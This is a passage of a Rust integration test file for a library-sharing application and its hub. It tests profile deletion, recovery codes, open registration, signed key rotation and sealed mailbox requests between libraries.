    let lib = Lib::registered(&hub).await;
    let (anna, secret, one_time) = lib.invite_someone(&hub, "Anna").await;
    let member = hub.redeem(&secret, &one_time, "anna").await;
    common::hub::push_personal(
        &hub,
        &member.token,
        &member.personal,
        "annotation",
        "anna-note",
        Some(serde_json::json!({ "note": "kept sealed" })),
    )
    .await;
    lib.sync().await;
    let account_id: shelfgauge::hub::AccountId = member.account.parse().unwrap();
    assert_eq!(
        shelfgauge::hub_client::backup::records(&lib.userdata.lock(), &account_id)
            .unwrap()
            .len(),
        1
    );
    let delete_uri = format!("/settings/profiles/{anna}/delete");
    let delete = || lib.post(&delete_uri, &[("name", "Anna")]);
    let deleted = delete().await;
    assert!(
        deleted.location().contains("deletion-scheduled"),
        "{}",
        deleted.location()
    );
    // The profile stays, its row tells the date and offers Cancel deletion.
    let profiles: i64 = lib.value(&format!("SELECT count(*) FROM profiles WHERE id = {anna}"));
    assert_eq!(profiles, 1);
    let page = lib.get("/settings/profiles").await.body;
    assert!(page.contains("read only until then"), "the date is shown");
    assert!(page.contains("Cancel deletion"));
    let kept = lib
        .post(&format!("/settings/profiles/{anna}/keep"), &[])
        .await;
    assert!(
        kept.location().contains("deletion-cancelled"),
        "{}",
        kept.location()
    );
    let (_, account) = hub
        .api(Method::GET, "account", Some(&member.token), None)
        .await;
    assert_eq!(account["delete_at"], serde_json::Value::Null);
    assert!(lib.account_of(ProfileId(anna)).unwrap().delete_at.is_none());

    // Deleted again: when the hub deletes the account, the profile goes here too.
    delete().await;
    lib.sync().await;
    let profiles: i64 = lib.value(&format!("SELECT count(*) FROM profiles WHERE id = {anna}"));
    assert_eq!(profiles, 1, "not before the hub's date");
    hub.state
        .hub()
        .expire(shelfgauge::annotations::now() + 15 * 86_400)
        .unwrap();
    lib.sync().await;
    let profiles: i64 = lib.value(&format!("SELECT count(*) FROM profiles WHERE id = {anna}"));
    assert_eq!(profiles, 0);
    // Its sealed backup goes with it.
    let account: shelfgauge::hub::AccountId = member.account.parse().unwrap();
    assert!(
        shelfgauge::hub_client::backup::records(&lib.userdata.lock(), &account)
            .unwrap()
            .is_empty()
    );
}

#[tokio::test]
async fn a_trusted_recovery_code_goes_with_the_reset_link_only() {
    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let (id, secret, one_time) = lib.invite_someone(&hub, "Olga").await;
    let olga = hub.redeem(&secret, &one_time, "olga").await;
    let key = AccountKey::new(
        URL_SAFE_NO_PAD
            .decode(&olga.payload.account_key)
            .unwrap()
            .try_into()
            .unwrap(),
    );
    let code = shelfgauge_core::recovery::RecoveryCode::from_random([5; 17]);
    common::hub::push_record(
        &hub,
        &olga.token,
        &key,
        "recovery_code",
        "code",
        Some(serde_json::json!({ "code": code.grouped(), "updated_at": 1 })),
    )
    .await;
    lib.sync().await;
    assert_eq!(
        lib.account_of(ProfileId(id))
            .unwrap()
            .recovery_code
            .as_deref(),
        Some(code.grouped().as_str())
    );
    let payload = |secret: String, one_time: AccountKey| {
        let hub = &hub;
        async move {
            let (_, preview) = hub
                .api(
                    Method::POST,
                    "invites/preview",
                    None,
                    Some(serde_json::json!({ "secret": secret })),
                )
                .await;
            keys::open_invite(
                &one_time,
                &URL_SAFE_NO_PAD
                    .decode(preview["payload"].as_str().unwrap())
                    .unwrap(),
            )
            .unwrap()
        }
    };
    let (secret, one_time) = lib.invite_link(&hub, id, "reset").await;
    assert_eq!(
        payload(secret, one_time).await.recovery_code.as_deref(),
        Some(code.grouped().as_str())
    );
    // Taken back: the library forgets it, and the next reset carries none.
    common::hub::push_record(&hub, &olga.token, &key, "recovery_code", "code", None).await;
    lib.sync().await;
    assert_eq!(lib.account_of(ProfileId(id)).unwrap().recovery_code, None);
    let (secret, one_time) = lib.invite_link(&hub, id, "reset").await;
    assert_eq!(payload(secret, one_time).await.recovery_code, None);
}

// V3 Phase 44: registration and probation, the library's side.

/// A hub with open registration and a small proof of work.
async fn open_hub(edit: impl FnOnce(&mut shelfgauge::hub::config::HubConfig)) -> TestHub {
    TestHub::start_with(|c| {
        c.libraries.registration = shelfgauge::hub::config::Registration::Open;
        c.libraries.registration_pow = 6;
        edit(c);
    })
    .await
}

async fn create_open(lib: &Lib, handle: &str) -> common::hub::Reply {
    lib.post(
        "/settings/hub",
        &[
            ("action", "create"),
            ("handle", handle),
            ("owner_name", "admin"),
            ("here", "on"),
        ],
    )
    .await
}

#[tokio::test]
async fn an_open_hub_takes_the_library_after_its_proof_of_work_in_the_background() {
    let hub = open_hub(|_| {}).await;
    let lib = Lib::new(&hub.url, "Home");
    let page = lib.get("/settings/hub").await;
    assert!(!page.body.contains("Hub invite code"), "open registration");
    let reply = create_open(&lib, "home").await;
    assert_eq!(reply.location(), "/settings/hub?done=registering");
    lib.registration_done().await;
    // The refreshed page says what came of it, no longer that it runs.
    let page = lib.get("/settings/hub?done=registering").await;
    assert!(
        page.body.contains("The library is on the hub."),
        "{}",
        page.body
    );
    assert!(
        !page.body.contains("Putting the library on the hub"),
        "{}",
        page.body
    );
    let library = lib.hub_library();
    assert_eq!(library.handle, "home");
    assert!(library.unused_delete_at.unwrap() > shelfgauge::annotations::now());
    // This computer as the first admin's device is no use of the library: its
    // registration and its rounds leave the probation as it is (decision 7).
    assert!(lib.account().unwrap().device.is_some());
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    assert!(lib.hub_library().unused_delete_at.is_some());
    let page = lib.get("/dashboard/hub").await;
    assert!(
        page.body
            .contains("Nobody has used the library on the hub yet"),
        "{}",
        page.body
    );
    // A sign-in on a device is the first use: the date goes at the next look.
    lib.phone(&hub).await;
    let page = lib.get("/dashboard/hub").await;
    assert!(
        !page.body.contains("Nobody has used the library"),
        "{}",
        page.body
    );
    assert_eq!(lib.hub_library().unused_delete_at, None);
}

#[tokio::test]
async fn a_refusal_of_the_hub_is_shown_once_and_never_retried() {
    let hub = open_hub(|_| {}).await;
    let other = Lib::new(&hub.url, "Other");
    create_open(&other, "home").await;
    other.registration_done().await;
    let lib = Lib::new(&hub.url, "Home");
    create_open(&lib, "h0me").await;
    lib.registration_done().await;
    let page = lib.get("/settings/hub").await;
    assert!(
        page.body.contains("looks like it, is taken"),
        "{}",
        page.body
    );
    // Not tried again: the page shows the form with the refusal until the next try.
    tokio::time::sleep(std::time::Duration::from_millis(300)).await;
    assert_eq!(hub.state.hub().libraries().unwrap().len(), 1);
    create_open(&lib, "homes").await;
    lib.registration_done().await;
    let page = lib.get("/settings/hub").await;
    assert!(!page.body.contains("is taken"), "{}", page.body);
    assert_eq!(lib.hub_library().handle, "homes");
}

#[tokio::test]
async fn a_pause_of_the_hub_is_waited_out() {
    let hub = open_hub(|_| {}).await;
    let now = shelfgauge::annotations::now();
    (hub.state.hub())
        .set_registration_pause(Some(now + 2), "a test", now)
        .unwrap();
    let lib = Lib::new(&hub.url, "Home");
    create_open(&lib, "home").await;
    let page = lib.get("/settings/hub").await;
    assert!(
        page.body.contains("http-equiv=\"refresh\""),
        "{}",
        page.body
    );
    // A second click while it runs starts nothing.
    let again = create_open(&lib, "home").await;
    assert!(
        again.body.contains("being put on the hub already"),
        "{}",
        again.body
    );
    lib.registration_done().await;
    assert_eq!(lib.hub_library().handle, "home");
}

#[tokio::test]
async fn closed_registration_shows_no_form() {
    let hub = TestHub::start_with(|c| {
        c.libraries.registration = shelfgauge::hub::config::Registration::Closed;
    })
    .await;
    let lib = Lib::new(&hub.url, "Home");
    let page = lib.get("/settings/hub").await;
    assert!(
        page.body.contains("The hub takes no new libraries"),
        "{}",
        page.body
    );
    let reply = create_open(&lib, "home").await;
    assert!(reply.body.contains("closed registration"), "{}", reply.body);
}

#[tokio::test]
async fn a_library_the_hub_deleted_as_unused_forgets_its_hub_data_and_says_why() {
    let hub = open_hub(|_| {}).await;
    let lib = Lib::new(&hub.url, "Home");
    create_open(&lib, "home").await;
    lib.registration_done().await;
    let now = shelfgauge::annotations::now();
    // The hub's sweep, a week on.
    hub.state.hub().expire(now + 8 * 86_400).unwrap();
    assert!(hub.state.hub().libraries().unwrap().is_empty());
    // Before the date the library was given, a refused token clears nothing.
    let page = lib.get("/settings/hub").await;
    assert!(
        page.body.contains("no longer knows this library"),
        "{}",
        page.body
    );
    assert_eq!(lib.hub_library().handle, "home");
    // After it, the hub data here goes (the date as if the library was a week old).
    {
        let conn = lib.userdata.lock();
        conn.execute(
            "UPDATE hub_library SET created_at = ?1, unused_delete_at = ?2",
            [now - 7 * 86_400 + 5, now - 3],
        )
        .unwrap();
    }
    let page = lib.get("/settings/hub").await;
    assert!(
        page.body
            .contains("removed from the hub because it was not used for 7 days"),
        "{}",
        page.body
    );
    assert!(
        shelfgauge::hub_client::store::library(&lib.userdata.lock())
            .unwrap()
            .is_none()
    );
    let page = lib.get("/settings/hub").await;
    assert!(page.body.contains("removed from the hub"), "{}", page.body);
    assert!(
        page.body.contains("Put the library on the hub"),
        "{}",
        page.body
    );
    // Put on the hub again, the message goes.
    create_open(&lib, "home").await;
    lib.registration_done().await;
    let page = lib.get("/settings/hub").await;
    assert!(!page.body.contains("removed from the hub"), "{}", page.body);
}

/// V3 Phase 45: a request is marked `seen` once, later than the request, and a
/// refusal still gets its reason after the `seen`.
#[tokio::test]
async fn a_request_is_seen_before_its_refusal_and_keeps_its_reason() {
    let hub = TestHub::start().await;
    let lib = showcase_library(&hub).await;
    let (token, key) = member_device(&hub, &lib, "Olga").await;
    open_folder(&lib, "sf", true).await;
    lib.sync().await;
    let gamma = catalog_id(&lib, "closed/gamma.fb2");
    let at = shelfgauge::annotations::now() + 3600;
    ask(&hub, &token, &key, &gamma, at).await;
    let seq_before = hub_seq(&hub, &token).await;
    lib.sync().await;
    let answer = request_answer(&hub, &token, &key, &gamma).await.unwrap();
    assert_eq!(answer["state"], "refused");
    assert_eq!(answer["reason"], "closed");
    assert!(
        answer["updated_at"].as_i64().unwrap() > at + 1,
        "after the seen"
    );
    // The seen and the refusal: two writes of the library.
    assert_eq!(hub_seq(&hub, &token).await, seq_before + 2);
    // Nothing is marked again at the next sync.
    lib.sync().await;
    assert_eq!(hub_seq(&hub, &token).await, seq_before + 2);
    assert_eq!(lib.value::<i64>("SELECT count(*) FROM hub_requests"), 0);
}

/// The account's newest `seq` on the hub.
async fn hub_seq(hub: &TestHub, token: &str) -> i64 {
    let (status, body) = hub
        .api(Method::GET, "sync?since=0", Some(token), None)
        .await;
    assert_eq!(status, StatusCode::OK);
    body["seq"].as_i64().unwrap()
}

/// V3 Phase 45: the contact window goes into the sealed catalog once there is a week
/// of history, and not with the online line off.
#[tokio::test]
async fn the_contact_window_goes_into_the_catalog_from_a_weeks_history() {
    use shelfgauge_core::catalog::hour_of_week;

    let hub = TestHub::start().await;
    let lib = showcase_library(&hub).await;
    let phone = lib.phone(&hub).await;
    let now_hour = shelfgauge::annotations::now() / 3600;
    // Online every evening 19–23 UTC for two weeks.
    let evenings: Vec<i64> = (now_hour - 14 * 24..now_hour)
        .filter(|h| (19..23).contains(&(h % 24)))
        .collect();
    // Three days only: no window yet.
    let short: Vec<i64> = evenings
        .iter()
        .copied()
        .filter(|h| *h >= now_hour - 3 * 24)
        .collect();
    shelfgauge::hub_client::presence::set_hours(&lib.userdata.lock(), &short).unwrap();
    lib.sync().await;
    let (_, index, _) = read_catalog(&hub, &lib, &phone.token).await;
    assert_eq!(index.window, None);

    shelfgauge::hub_client::presence::set_hours(&lib.userdata.lock(), &evenings).unwrap();
    lib.sync().await;
    let (_, index, _) = read_catalog(&hub, &lib, &phone.token).await;
    let window = index.window.expect("a window");
    assert!(!window.always);
    let hours = window.hour_list();
    assert_eq!(hours.len(), 7 * 4);
    assert!(hours.iter().all(|h| (19..23).contains(&(h % 24))));
    assert!(window.has(hour_of_week(evenings[0] * 3600)));

    // The online line off: no window either.
    let mut config = (*lib.state.config()).clone();
    config.hub.show_online = false;
    lib.state.live_config().set(config);
    lib.sync().await;
    let (_, index, _) = read_catalog(&hub, &lib, &phone.token).await;
    assert_eq!(index.window, None);
}

/// V3 Phase 45, one session: a library back after days serves the requests that
/// waited before it uploads its changed catalog, so the catalog it uploads in the same
/// round already names the publications just made.
#[tokio::test]
async fn a_library_back_after_days_serves_requests_before_the_catalog() {
    let hub = TestHub::start().await;
    let lib = showcase_library(&hub).await;
    let (token, key) = member_device(&hub, &lib, "Olga").await;
    open_folder(&lib, "sf", true).await;
    lib.sync().await;
    let beta = catalog_id(&lib, "sf/inner/beta.fb2");
    // While the library is off: a member asks, and the Showcase changed (a folder
    // closed) so the catalog has to be uploaded again.
    ask(&hub, &token, &key, &beta, shelfgauge::annotations::now()).await;
    open_folder(&lib, "sf", false).await;
    open_folder(&lib, "sf/inner", true).await;
    let (before, _, _) = read_catalog(&hub, &lib, &token).await;

    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    assert_eq!(
        request_answer(&hub, &token, &key, &beta).await,
        None,
        "served"
    );
    let (after, _, entries) = read_catalog(&hub, &lib, &token).await;
    assert_ne!(after, before, "the catalog was uploaded in the same round");
    assert_eq!(titles(&entries), ["Beta"]);
    assert!(
        entries[0].publication.is_some(),
        "the catalog names the publication made before it"
    );
}

/// Settings → Hub (V3 Phase 56.5): the sections are folded and their lines say how
/// things stand; the one just saved, or refused, is open.
#[tokio::test]
async fn the_sections_of_the_hub_settings_fold() {
    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let open = |body: &str| -> Vec<String> {
        body.split("<details class=\"settings-section fold\" id=\"")
            .skip(1)
            .filter_map(|s| s.split_once('>')?.0.strip_suffix("\" open"))
            .map(str::to_owned)
            .collect()
    };
    let none = Vec::<String>::new();

    let page = lib.get("/settings/hub").await;
    assert_eq!(
        page.body
            .matches("<details class=\"settings-section fold\"")
            .count(),
        9
    );
    assert_eq!(open(&page.body), none, "{}", page.body);
    for line in [
        "recovery code</h2> <span class=\"fold-state warn\">none yet</span>",
        "Who may ask for the catalog</h2> <span class=\"fold-state\">Closed</span>",
        "Sharing books</h2> <span class=\"fold-state\">",
    ] {
        assert!(page.body.contains(line), "{line}: {}", page.body);
    }

    let saved = lib
        .post(
            "/settings/hub",
            &[("action", "mode"), ("mode", "automatic")],
        )
        .await;
    let page = lib.get(saved.location()).await;
    assert_eq!(open(&page.body), ["hub-mode"]);
    assert!(
        page.body
            .contains("<span class=\"fold-state\">Automatic</span>"),
        "{}",
        page.body
    );

    let refused = lib
        .post(
            "/settings/hub",
            &[("action", "card"), ("card_languages", "en_US")],
        )
        .await;
    assert_eq!(refused.status, StatusCode::UNPROCESSABLE_ENTITY);
    assert_eq!(open(&refused.body), ["hub-card"]);
    let refused = lib
        .post("/settings/hub", &[("action", "delete"), ("confirm", "no")])
        .await;
    assert_eq!(open(&refused.body), ["hub-delete"]);

    // The code just made is shown at once, and the line has its date from then on.
    let made = lib.post("/settings/hub", &[("action", "make_code")]).await;
    assert_eq!(open(&made.body), ["hub-recovery"]);
    let page = lib.get("/settings/hub").await;
    assert_eq!(open(&page.body), none);
    assert!(!page.body.contains(">none yet</span>"), "{}", page.body);

    // An unknown value opens nothing.
    let page = lib.get("/settings/hub?done=nothing").await;
    assert_eq!(open(&page.body), none);
}

/// V3 Phase 48: the library makes its key pairs, publishes them and its card with its
/// round, announces a change signed by the old keys, starts again above the floor
/// after the operator's reset, and refuses to overwrite keys it does not hold.
#[tokio::test]
async fn the_library_publishes_its_keys_and_card_and_changes_them_signed() {
    use shelfgauge_core::card::{Found, Verdict, judge};
    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let phone = lib.phone(&hub).await;
    let handle = lib.hub_library().handle;
    let host = hub.url.trim_start_matches("http://").to_owned();
    let address = format!("{handle}@{host}");
    let lookup = |since: Option<u32>| {
        let mut body = serde_json::json!({ "address": handle });
        if let Some(since) = since {
            body["since"] = serde_json::json!(since);
        }
        let (hub, token) = (&hub, phone.token.clone());
        async move {
            let (status, json) = hub
                .api(Method::POST, "lookup", Some(&token), Some(body))
                .await;
            assert_eq!(status, StatusCode::OK, "{json}");
            serde_json::from_value::<Found>(json).unwrap()
        }
    };

    // A card text that breaks the limits is refused on the page.
    let refused = lib
        .post(
            "/settings/hub",
            &[("action", "card"), ("card_languages", "en_US")],
        )
        .await;
    assert_eq!(refused.status, StatusCode::UNPROCESSABLE_ENTITY);
    let saved = lib
        .post(
            "/settings/hub",
            &[
                ("action", "card"),
                ("card_name", "The Smiths"),
                ("card_description", "Old books."),
                ("card_languages", "en, ru"),
            ],
        )
        .await;
    assert_eq!(saved.location(), "/settings/hub?done=card");
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let found = lookup(None).await;
    assert_eq!(found.keys.as_ref().unwrap().generation, 1);
    let first = judge(&found, &address, &host, None, 0);
    assert_eq!(first.verdict, Verdict::New);
    let card = first.card.unwrap();
    assert_eq!(
        (card.name.as_str(), card.languages.clone()),
        ("The Smiths", vec!["en".to_owned(), "ru".to_owned()])
    );
    let pin = first.pin.unwrap();
    // Another round publishes nothing new.
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    assert_eq!(
        judge(&lookup(Some(1)).await, &address, &host, Some(&pin), 0).verdict,
        Verdict::Same
    );

    // Change library keys: signed by the old ones.
    let changed = lib
        .post("/settings/hub", &[("action", "change_keys")])
        .await;
    assert_eq!(changed.location(), "/settings/hub?done=keys");
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let found = lookup(Some(1)).await;
    let judged = judge(&found, &address, &host, Some(&pin), 0);
    assert!(
        matches!(judged.verdict, Verdict::SignedChange { .. }),
        "{judged:?}"
    );
    assert_eq!(
        judged.card.unwrap().generation,
        2,
        "the card was signed again"
    );
    let kept: i64 = lib.value("SELECT count(*) FROM hub_library_keypairs");
    assert_eq!(
        kept, 2,
        "the retired generation is kept for requests in flight"
    );

    // The operator's reset (the library lost its keys): a first set above the floor.
    let id = hub.state.hub().libraries().unwrap()[0].id;
    hub.state
        .hub()
        .reset_library_keys(id, "asked", shelfgauge::annotations::now())
        .unwrap();
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let found = lookup(Some(1)).await;
    assert_eq!(found.keys.as_ref().unwrap().generation, 3);
    assert!(found.card.is_some());
    assert_eq!(
        judge(&found, &address, &host, Some(&pin), 0).verdict,
        Verdict::Changed,
        "readers are warned of an unsigned change"
    );

    // Keys this computer does not hold (an old copy of the folder): nothing is
    // overwritten, and the page says to ask the operator.
    lib.sql("DELETE FROM hub_library_keypairs");
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    assert_eq!(lib.value::<i64>("SELECT keys_differ FROM hub_library"), 1);
    assert_eq!(lookup(None).await.keys.unwrap().generation, 3);
    let page = lib.get("/settings/hub").await;
    assert!(page.body.contains("reset-keys"), "{}", page.body);
    assert!(page.body.contains(&format!("/to#{handle}")));
}

/// V3 Phase 56.12: retired keys are kept as long as the hub keeps a request, and none is
/// deleted in a round in which the hub does not say how long that is.
#[tokio::test]
async fn retired_keys_stay_while_the_hub_does_not_say_how_long_a_request_waits() {
    use axum::extract::Request;
    use axum::middleware::Next;
    use axum::response::IntoResponse;
    let hub = TestHub::start_with(|config| config.lending.access_request_days = 90).await;
    let lib = Lib::registered(&hub).await;
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    lib.post("/settings/hub", &[("action", "change_keys")])
        .await;
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let retired_days_ago = |days: i64| {
        lib.sql(&format!(
            "UPDATE hub_library_keypairs SET retired_at = {}
             WHERE retired_at IS NOT NULL",
            shelfgauge::annotations::now() - days * 86_400
        ));
    };
    let kept = || lib.value::<i64>("SELECT count(*) FROM hub_library_keypairs");
    retired_days_ago(40);

    // The same hub, whose `GET /api/info` fails.
    let asked = Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let count = Arc::clone(&asked);
    let host = header::HeaderValue::from_str(hub.url.trim_start_matches("http://")).unwrap();
    let port = serve(hub.app.clone().layer(axum::middleware::from_fn(
        move |mut req: Request, next: Next| {
            let count = Arc::clone(&count);
            req.headers_mut().insert(header::HOST, host.clone());
            async move {
                if req.uri().path() == "/api/info" {
                    count.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
                    return StatusCode::INTERNAL_SERVER_ERROR.into_response();
                }
                next.run(req).await
            }
        },
    )))
    .await;
    point_at(&lib, &format!("http://127.0.0.1:{port}"));
    shelfgauge::web::hub_sync::round_once(&lib.state).await;
    assert!(asked.load(std::sync::atomic::Ordering::SeqCst) > 0);
    assert_eq!(
        kept(),
        2,
        "a request may still wait, sealed to the old keys"
    );

    // The hub answers: 40 of its 90 days are over, then all of them.
    point_at(&lib, &hub.url);
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    assert_eq!(kept(), 2);
    retired_days_ago(91);
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    assert_eq!(kept(), 1);
}

/// The library's mailbox (V3 Phase 49): in its session the library opens what people
/// of other libraries wrote to it, with the generation the record names (a retired one
/// too), deletes on the hub what does not open under its stamp, and forgets what was
/// withdrawn.
#[tokio::test]
async fn the_library_opens_its_mailbox_in_its_session() {
    use shelfgauge::hub_client::mailbox;
    use shelfgauge_core::card::Found;
    use shelfgauge_core::mailbox::{ACCESS_REQUEST, Envelope, seal};

    let hub = TestHub::start_with(|c| c.libraries.probation_days = 0).await;
    let lib = Lib::registered(&hub).await;
    // It takes requests (V3 Phase 50): published with its card in the round.
    shelfgauge::hub_client::library_keys::set_card_mode(&lib.userdata.lock(), true).unwrap();
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let library = lib.hub_library().library_id;

    // Someone of another library, with a device.
    let (status, created) = hub
        .api(
            Method::POST,
            "libraries",
            None,
            Some(serde_json::json!({
                "handle": "brothers", "owner_name": "olga", "invite": hub.invite(),
            })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{created}");
    let brothers = created["token"].as_str().unwrap().to_owned();
    let (_, pairing) = hub
        .api(
            Method::POST,
            "pairings",
            Some(&brothers),
            Some(serde_json::json!({ "payload": "c2xvdHM" })),
        )
        .await;
    let (status, paired) = hub
        .api(
            Method::POST,
            "pair",
            None,
            Some(serde_json::json!({ "secret": pairing["secret"] })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{paired}");
    let olga = paired["token"].as_str().unwrap().to_owned();
    let account: shelfgauge::hub::AccountId = paired["account"].as_str().unwrap().parse().unwrap();

    let (_, found) = hub
        .api(
            Method::POST,
            "lookup",
            Some(&olga),
            Some(serde_json::json!({ "address": "home" })),
        )
        .await;
    let keys = serde_json::from_value::<Found>(found)
        .unwrap()
        .keys
        .unwrap();
    // A readable request (V3 Phase 50: one that is not is deleted unanswered).
    let request_plain = {
        let request = shelfgauge_core::access::Request::new(
            &[5; 32],
            &shelfgauge_core::access::token_text(&[6; 32]),
            "Olga",
            None,
        );
        let mut plain = vec![shelfgauge_core::access::REQUEST_VERSION];
        plain.extend(serde_json::to_vec(&request).unwrap());
        shelfgauge_core::publication::pad(&plain)
    };
    let sealed_as = |record_id: &str, plain: &[u8]| {
        let envelope = Envelope {
            kind: ACCESS_REQUEST,
            library: library.as_bytes(),
            sender: account.as_bytes(),
            record_id,
        };
        let mut ephemeral = [0u8; 32];
        getrandom::fill(&mut ephemeral).unwrap();
        seal(&keys.seal.0, keys.generation, &envelope, plain, ephemeral).unwrap()
    };
    let write = |id: &str, data: Vec<u8>| {
        let body = serde_json::json!({
            "library": library.to_string(), "kind": ACCESS_REQUEST, "id": id,
            "data": URL_SAFE_NO_PAD.encode(data),
        });
        let (hub, olga) = (&hub, olga.clone());
        async move {
            let (status, json) = hub
                .api(Method::POST, "mailbox", Some(&olga), Some(body))
                .await;
            assert_eq!(status, StatusCode::OK, "{json}");
        }
    };

    // Sealed for another record id: it does not open, and goes from the hub.
    write("copy", sealed_as("r1", &request_plain)).await;
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    assert!(
        mailbox::kept(&lib.userdata.lock(), shelfgauge::annotations::now())
            .unwrap()
            .is_empty()
    );
    let (_, pulled) = hub
        .api(
            Method::GET,
            "library/mailbox",
            Some(lib.hub_library().token.as_str()),
            None,
        )
        .await;
    assert!(pulled["records"][0]["data"].is_null(), "{pulled}");

    // Written before a change of the library's keys, opened with the retired ones.
    write("r1", sealed_as("r1", &request_plain)).await;
    let changed = lib
        .post("/settings/hub", &[("action", "change_keys")])
        .await;
    assert_eq!(changed.location(), "/settings/hub?done=keys");
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let kept = mailbox::kept(&lib.userdata.lock(), shelfgauge::annotations::now()).unwrap();
    assert_eq!(kept.len(), 1);
    assert_eq!(
        (
            kept[0].record_id.as_str(),
            kept[0].sender_account,
            kept[0].sender_address.as_str(),
            kept[0].generation,
            kept[0].plain.as_slice()
        ),
        ("r1", account, "olga.brothers", 1, request_plain.as_slice())
    );
    // Kept on the hub too until handled: the sender's one open request.
    let (status, _) = hub
        .api(
            Method::POST,
            "mailbox",
            Some(&olga),
            Some(serde_json::json!({
                "library": library.to_string(), "kind": ACCESS_REQUEST, "id": "r2",
                "data": URL_SAFE_NO_PAD.encode(sealed_as("r2", &request_plain)),
            })),
        )
        .await;
    assert_eq!(status, StatusCode::CONFLICT);

    // Withdrawn by its sender, forgotten here.
    let (status, json) = hub
        .api(
            Method::POST,
            "mailbox/withdraw",
            Some(&olga),
            Some(serde_json::json!({ "library": library.to_string(), "id": "r1" })),
        )
        .await;
    assert_eq!(
        (status, &json["withdrawn"]),
        (StatusCode::OK, &serde_json::json!(true))
    );
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    assert!(
        mailbox::kept(&lib.userdata.lock(), shelfgauge::annotations::now())
            .unwrap()
            .is_empty()
    );
    let seq: i64 = lib.value("SELECT mailbox_seq FROM hub_library");
    assert_eq!(seq, 4, "copy, its deletion, r1, its withdrawal");
}

/// An outsider of the library `handle` (its owner `name`, with a paired device): the
/// device's token and the account's public id.
async fn outsider(hub: &TestHub, handle: &str, name: &str) -> (String, shelfgauge::hub::AccountId) {
    let (status, created) = hub
        .api(
            Method::POST,
            "libraries",
            None,
            Some(serde_json::json!({
                "handle": handle, "owner_name": name, "invite": hub.invite(),
            })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{created}");
    let owner = created["token"].as_str().unwrap().to_owned();
    let (_, pairing) = hub
        .api(
            Method::POST,
            "pairings",
            Some(&owner),
            Some(serde_json::json!({ "payload": "c2xvdHM" })),
        )
        .await;
    let (status, paired) = hub
        .api(
            Method::POST,
            "pair",
            None,
            Some(serde_json::json!({ "secret": pairing["secret"] })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{paired}");
    (
        paired["token"].as_str().unwrap().to_owned(),
        paired["account"].as_str().unwrap().parse().unwrap(),
    )
}

/// A person asking a library for its catalog, as the reader does (V3 Phase 50).
struct Asker {
    token: String,
    account: shelfgauge::hub::AccountId,
    one_time: shelfgauge_core::crypto::SealKey,
    reply: String,
    request_id: String,
}

impl Asker {
    fn new(token: &str, account: shelfgauge::hub::AccountId, request_id: &str) -> Self {
        let mut seed = [0u8; 32];
        getrandom::fill(&mut seed).unwrap();
        let mut reply = [0u8; 32];
        getrandom::fill(&mut reply).unwrap();
        Self {
            token: token.to_owned(),
            account,
            one_time: shelfgauge_core::crypto::SealKey::from_seed(seed),
            reply: shelfgauge_core::access::token_text(&reply),
            request_id: request_id.to_owned(),
        }
    }

    fn binding<'a>(
        &'a self,
        library: &'a shelfgauge::hub::AccountId,
    ) -> shelfgauge_core::access::Binding<'a> {
        shelfgauge_core::access::Binding {
            library: library.as_bytes(),
            requester: self.account.as_bytes(),
            request_id: &self.request_id,
        }
    }

    /// Writes the request into `library`'s mailbox; the hub's status and answer.
    async fn ask(
        &self,
        hub: &TestHub,
        library: &shelfgauge::hub::AccountId,
        name: &str,
    ) -> (StatusCode, serde_json::Value) {
        use shelfgauge_core::access::{Request, seal_request, token_hash};
        let (_, found) = hub
            .api(
                Method::POST,
                "lookup",
                Some(&self.token),
                Some(serde_json::json!({ "address": "home" })),
            )
            .await;
        let keys = serde_json::from_value::<shelfgauge_core::card::Found>(found)
            .unwrap()
            .keys
            .unwrap();
        let request = Request::new(
            &self.one_time.public(),
            &self.reply,
            name,
            Some("From the circle"),
        );
        let mut ephemeral = [0u8; 32];
        getrandom::fill(&mut ephemeral).unwrap();
        let sealed = seal_request(
            &keys.seal.0,
            keys.generation,
            &self.binding(library),
            &request,
            ephemeral,
        )
        .unwrap();
        hub.api(
            Method::POST,
            "mailbox",
            Some(&self.token),
            Some(serde_json::json!({
                "library": library.to_string(), "kind": "access_request",
                "id": self.request_id, "data": URL_SAFE_NO_PAD.encode(sealed),
                "reply": URL_SAFE_NO_PAD.encode(token_hash(&self.reply)),
            })),
        )
        .await
    }

    /// Asks `library` for the book `book` (its audience catalog id, hex) as the reader
    /// does (V3 Phase 52): a `book_request` with the record id `id`.
    async fn ask_book(
        &self,
        hub: &TestHub,
        library: &shelfgauge::hub::AccountId,
        book: &str,
        id: &str,
    ) -> (StatusCode, serde_json::Value) {
        use shelfgauge_core::access::{Binding, BookRequest, seal_book_request};
        let (_, found) = hub
            .api(
                Method::POST,
                "lookup",
                Some(&self.token),
                Some(serde_json::json!({ "address": "home" })),
            )
            .await;
        let keys = serde_json::from_value::<shelfgauge_core::card::Found>(found)
            .unwrap()
            .keys
            .unwrap();
        let binding = Binding {
            library: library.as_bytes(),
            requester: self.account.as_bytes(),
            request_id: id,
        };
        let mut ephemeral = [0u8; 32];
        getrandom::fill(&mut ephemeral).unwrap();
        let request = BookRequest {
            book: book.to_owned(),
